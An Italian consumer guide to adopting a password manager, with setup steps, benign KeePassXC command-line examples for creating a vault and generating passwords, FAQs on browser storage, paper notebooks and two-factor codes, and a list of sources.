Se un archivio è già uscito, cambiare la password principale **non basta**: chi ha la copia vecchia la attacca con la password vecchia. Vanno cambiate le password che contiene, partendo da email, banca e amministrazione. Il resto del lavoro è nella guida al [data breach](/articoli/data-breach/).

## Come iniziare a usare un password manager, passo per passo

Non devi spostare tutto il primo giorno: parti dagli account che contano.

1. **Scegline uno** con la tabella qui sopra e scaricalo dal sito ufficiale.
2. **Crea la password principale** con sei parole casuali. Scrivila su un foglio e chiudilo in un cassetto sicuro finché non la sai a memoria.
3. **Prepara il recupero** e attiva la verifica in due passaggi.
4. **Installa app ed estensione** su telefono e computer e imposta il blocco automatico.
5. **Importa le password del browser.** Il file esportato (CSV) è in chiaro: importalo, poi cancellalo e svuota il cestino.
6. **Cambia le password importanti**: email per prima, poi banca, social e negozi con la carta salvata. Falle generare da 20 caratteri.
7. **Spegni il salvataggio nel browser**, così non restano due archivi diversi.
8. **Sistema gli altri siti** man mano che ci entri.

Con KeePassXC puoi fare i primi passi anche dal terminale:

```bash
# Sei parole casuali per la password principale
keepassxc-cli diceware -W 6
# Crea l'archivio e chiede la password
keepassxc-cli db-create -p Vault.kdbx
# Aggiunge un account con una password generata di 24 caratteri
keepassxc-cli add -u james.miller --url https://intranet.example -g -L 24 Vault.kdbx Intranet
# Mostra tipo di protezione e numero di password deboli
keepassxc-cli db-info Vault.kdbx
```

Nella nostra prova con la versione 2.7.6, `db-create` ha usato la KDF basata su AES con un milione di giri. Se vuoi Argon2, più resistente alle schede grafiche, crea l'archivio dall'interfaccia e controlla le impostazioni di cifratura.

## Domande frequenti sui password manager

### Meglio il browser o un programma separato?

Il browser va benissimo se lo tieni aggiornato, blocchi il dispositivo e usi sempre lo stesso ecosistema. Il programma separato è meglio con dispositivi diversi, password da condividere o un lavoro in cui l'utente di Windows è un bersaglio, perché ha una sua password e un suo blocco.

### Si possono scrivere le password su un quaderno?

Sì, è meno assurdo di quanto sembri. Un quaderno non si ruba da Internet. Si perde, brucia e lo legge chi entra in casa, e non ti avvisa se la pagina è falsa. È accettabile per chi non usa un programma, purché le password siano diverse e il quaderno stia chiuso in casa, lontano dal computer. Non scrivere «password della banca»: usa un richiamo che capisci solo tu.

### I codici di verifica vanno nello stesso archivio?

È comodo e resta molto meglio che non averli. Però chi apre l'archivio ha password e codice insieme. Per email, banca e per il gestore stesso tieni il secondo fattore fuori: una chiave fisica o un'app separata.

## Fonti

- [NCSC: che cosa pensa dei password manager](https://www.ncsc.gov.uk/blog-post/what-does-ncsc-think-password-managers)
- [NVD: CVE-2023-32784, password principale di KeePass in memoria](https://nvd.nist.gov/vuln/detail/CVE-2023-32784)
- [Hashcat: tipi di hash, con la prova di HackITA su archivi inventati](https://hashcat.net/wiki/doku.php?id=example_hashes)
